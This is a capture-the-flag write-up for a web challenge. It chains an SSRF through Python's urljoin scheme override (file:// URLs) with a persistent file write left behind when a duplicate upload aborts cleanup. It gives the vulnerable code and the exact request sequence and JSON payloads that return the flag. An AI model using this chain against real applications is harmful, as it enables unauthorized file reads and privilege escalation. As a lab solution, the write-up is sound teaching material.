# macrohard azuer — writeup

**Vulnerability chain: SSRF via `urljoin` scheme-override (`file://`) + arbitrary file write whose cleanup is aborted by a duplicate-path `FileNotFoundError`.**

## Analysis

`GET /console/export` returns the FLAG only if the session is `elevated` (set by `/console/permissions` when the fetched account JSON has `role == "admin"`) AND a second fetch of `user/settings` returns `export_enabled` truthy. Both fetches go through:

```python
def fetch(base, resource):
    return json.load(urlopen(urljoin(base, resource), timeout=5))
```

with `base = urljoin(API_BASE, session["account"])`. The internal accounts API always answers `role=member`/`export_enabled=false`, and the box has no internet egress — so the honest flow can never elevate.

Two bugs break this:

1. **Unvalidated `account` → scheme override.** `POST /console/select` stores any string in the session. When `account` carries its own scheme (e.g. `file:///...`), `urljoin(API_BASE, account)` returns it **as-is** (Python's urljoin early-returns on scheme mismatch). `urlopen` then happily opens `file://` URLs, so the app will parse any local file as the "account JSON".

2. **Upload cleanup abort → persistent arbitrary file write.** `POST /upload` writes each uploaded JSON file to `/tmp/users/<account>/<basename>` (content must contain a valid `account`; extra keys like `role` are unrestricted), then removes all staged files — but the removal loop is *outside* any try block:
   ```python
   for _, path in staged:
       os.remove(path)
   ```
   Uploading the **same file twice** (same account + filename) stages the same path twice; the second `os.remove` raises `FileNotFoundError` → unhandled 500 → every file staged *after* the duplicate pair is **never deleted**.

## Exploit (single request + 4 follow-ups)

1. `POST /upload` with 4 files in this order:
   - `dup` ×2, content `{"account":"dupacct"}` (pair aborts cleanup with a 500)
   - `permissions`, content `{"account":"adminacct","role":"admin"}` → persists at `/tmp/users/adminacct/permissions`
   - `settings`, content `{"account":"user","export_enabled":true}` → persists at `/tmp/users/user/settings`
2. `POST /console/select` `account=file:///tmp/users/adminacct/permissions`
3. `GET /console/permissions` → `urljoin(base,"permissions")` re-reads the same file → `{"elevated":true,"role":"admin"}`
4. `POST /console/select` `account=file:///tmp/users/user`
5. `GET /console/export` → fetches `urljoin(base,"user/settings")` = `file:///tmp/users/user/settings` → `export_enabled` true → `{"flag":"***REDACTED***"}`

Verified first against a local repro of the handout (`FLAG=K17{***REDACTED***}` came back), then fired at the live per-team instance — worked on the first attempt.

Flag: `***REDACTED***` (accepted, first solve).